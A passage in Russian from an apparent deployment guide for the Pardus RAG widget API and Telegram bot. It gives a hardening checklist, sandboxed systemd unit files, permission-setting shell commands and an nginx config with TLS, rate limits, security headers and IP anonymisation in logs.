7. [ ] Харденинг юнитов (ниже); `StartLimit*`, `RestartPreventExitStatus` и перехват `InvalidToken` без печати токена; фильтр секретов в логах.
8. [ ] Атомарная запись индекса + файловая блокировка; сервисы не пересобирают индекс при старте; `/reindex` — с lock или убрать.
9. [ ] SQLite: WAL, `busy_timeout=15000`, `try/except` вокруг `storage.log`; бэкап через `.backup`.
10. [ ] Lock-файл с хешами (`pip-compile --generate-hashes`), верхние границы мажоров, `pip-audit` перед каждым деплоем.
11. [ ] CSV: экранирование формул.
12. [ ] Бот: `concurrent_updates(8)`, per-user лимит, фильтр `edited_message`.
13. [ ] Безопасные тексты ошибок пользователю; fallback в BM25 при сбое эмбеддинга.
14. [ ] Парсинг `TELEGRAM_ADMIN_IDS` с валидацией и предупреждением.
15. [ ] Процедура обновления с бэкапом БД и откатом (выше); мониторинг расходов OpenAI и `journalctl -p err`.

---

## Готовые юниты systemd

Предполагается: код и venv принадлежат `root` (`/opt/pardus`), запись — только в `/opt/pardus/data`, секреты — `/etc/pardus/pardus.env` (`root:pardus 0640`). Проверка: `systemd-analyze security pardus-api`.

`/etc/systemd/system/pardus-api.service`
```ini
[Unit]
Description=Pardus RAG web widget API
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=300
StartLimitBurst=5

[Service]
Type=simple
User=pardus
Group=pardus
WorkingDirectory=/opt/pardus
EnvironmentFile=/etc/pardus/pardus.env
Environment=PYTHONUNBUFFERED=1 PYTHONDONTWRITEBYTECODE=1
ExecStart=/opt/pardus/.venv/bin/uvicorn pardus.api:app --host 127.0.0.1 --port 8000 --workers 1 \
    --proxy-headers --forwarded-allow-ips 127.0.0.1 --no-server-header --timeout-keep-alive 5 \
    --limit-concurrency 64
Restart=on-failure
RestartSec=5
RestartPreventExitStatus=78
TimeoutStopSec=30

# --- харденинг ---
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
ReadWritePaths=/opt/pardus/data
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectKernelLogs=yes
ProtectControlGroups=yes
ProtectClock=yes
ProtectHostname=yes
ProtectProc=invisible
ProcSubset=pid
RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
RestrictNamespaces=yes
RestrictRealtime=yes
RestrictSUIDSGID=yes
LockPersonality=yes
MemoryDenyWriteExecute=yes
RemoveIPC=yes
CapabilityBoundingSet=
AmbientCapabilities=
SystemCallArchitectures=native
SystemCallFilter=@system-service
SystemCallFilter=~@privileged @resources
UMask=0077
MemoryMax=768M
TasksMax=128
LimitNOFILE=4096

[Install]
WantedBy=multi-user.target
```
(Если numpy/BLAS упадёт с `MemoryDenyWriteExecute=yes` — убрать эту строку; на стандартных колёсах numpy проблем не бывает.)

`/etc/systemd/system/pardus-bot.service`
```ini
[Unit]
Description=Pardus RAG Telegram bot
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=300
StartLimitBurst=5

[Service]
Type=simple
User=pardus
Group=pardus
WorkingDirectory=/opt/pardus
EnvironmentFile=/etc/pardus/pardus.env
Environment=PYTHONUNBUFFERED=1 PYTHONDONTWRITEBYTECODE=1
ExecStart=/opt/pardus/.venv/bin/python -m pardus.bot
Restart=on-failure
RestartSec=10
RestartPreventExitStatus=78
TimeoutStopSec=30

NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
ReadWritePaths=/opt/pardus/data
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectKernelLogs=yes
ProtectControlGroups=yes
ProtectClock=yes
ProtectHostname=yes
ProtectProc=invisible
ProcSubset=pid
RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
RestrictNamespaces=yes
RestrictRealtime=yes
RestrictSUIDSGID=yes
LockPersonality=yes
MemoryDenyWriteExecute=yes
RemoveIPC=yes
CapabilityBoundingSet=
AmbientCapabilities=
SystemCallArchitectures=native
SystemCallFilter=@system-service
SystemCallFilter=~@privileged @resources
UMask=0077
MemoryMax=512M
TasksMax=64

[Install]
WantedBy=multi-user.target
```
Подготовка:
```bash
sudo install -d -m 0750 -o root -g pardus /etc/pardus
sudo install -m 0640 -o root -g pardus /opt/pardus/env.example /etc/pardus/pardus.env && sudoedit /etc/pardus/pardus.env
sudo chown -R root:root /opt/pardus && sudo install -d -m 0750 -o pardus -g pardus /opt/pardus/data
# journald: /etc/systemd/journald.conf → MaxRetentionSec=14day
```

## Готовый конфиг nginx

`/etc/nginx/sites-available/pardus` (сертификат — `certbot certonly --webroot -w /var/www/certbot -d pardus.example.com`)
```nginx
# --- в http {} (например /etc/nginx/conf.d/pardus-limits.conf) ---
limit_req_zone  $binary_remote_addr zone=pardus_chat:10m rate=6r/m;    # 1 вопрос / 10 с в среднем
limit_req_zone  $binary_remote_addr zone=pardus_misc:10m rate=10r/s;
limit_conn_zone $binary_remote_addr zone=pardus_conn:10m;
limit_req_status 429;
limit_conn_status 429;
server_tokens off;

# анонимизация IP в логах (152-ФЗ/GDPR): обнуляем последний октет / последние 80 бит IPv6
map $remote_addr $pardus_anon_ip {
    ~(?P<ip>\d+\.\d+\.\d+)\.\d+    $ip.0;
    ~(?P<ip>[^:]+:[^:]+:[^:]+):    $ip::;
    default                        0.0.0.0;
}
log_format pardus_anon '$pardus_anon_ip - [$time_local] "$request_method $uri" $status $body_bytes_sent $request_time';

# --- сайт ---
server {
    listen 80;
    listen [::]:80;
    server_name pardus.example.com;
    location /.well-known/acme-challenge/ { root /var/www/certbot; }
    location / { return 301 https://$host$request_uri; }
}

server {
    listen 443 ssl;
    listen [::]:443 ssl;
    http2 on;
    server_name pardus.example.com;

    ssl_certificate     /etc/letsencrypt/live/pardus.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/pardus.example.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_prefer_server_ciphers off;
    ssl_session_cache shared:pardus_ssl:10m;
    ssl_session_tickets off;

    access_log /var/log/nginx/pardus.access.log pardus_anon;
    error_log  /var/log/nginx/pardus.error.log warn;

    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Referrer-Policy "strict-origin-when-cross-origin" always;
    add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
    # демо-страница может встраиваться только своими сайтами; widget.js встраивается <script>, это не ограничивает
    add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; frame-ancestors 'self' https://www.example-clinic-site.ru" always;

    client_max_body_size 16k;
    client_body_timeout 10s;
    client_header_timeout 10s;
    keepalive_timeout 15s;
    limit_conn pardus_conn 10;

    proxy_http_version 1.1;
    proxy_set_header Host              $host;
    proxy_set_header X-Real-IP         $remote_addr;
    proxy_set_header X-Forwarded-For   $remote_addr;      # не $proxy_add_x_forwarded_for: клиент не должен подделать свой IP
    proxy_set_header X-Forwarded-Proto $scheme;
    proxy_set_header Connection        "";
    proxy_hide_header Server;

    # закрыть служебное
    location ~ ^/(docs|redoc|openapi\.json)(/|$) { return 404; }
    location = /health { allow 127.0.0.1; allow ::1; deny all; proxy_pass http://127.0.0.1:8000; }

    location = /chat {
        limit_except POST OPTIONS { deny all; }
        limit_req  zone=pardus_chat burst=5 nodelay;
        limit_conn pardus_conn 3;
        proxy_connect_timeout 5s;
        proxy_send_timeout    15s;
        proxy_read_timeout    120s;   # ответ LLM на 600–900 токенов + очередь; больше 120 с пользователь всё равно не ждёт
        proxy_pass http://127.0.0.1:8000;
    }

    location /static/ {
        limit_req zone=pardus_misc burst=20 nodelay;
        expires 1h;
        proxy_pass http://127.0.0.1:8000;
    }

    location = / {
        limit_req zone=pardus_misc burst=20 nodelay;
        proxy_pass http://127.0.0.1:8000;
    }

    location / { return 404; }
}
```
Ротация `/var/log/nginx/pardus.*.log` — logrotate `daily`, `rotate 14`. Если виджет встраивается на сторонний сайт, CORS настраивается в приложении (`allow_origins=[...]`), не в nginx.
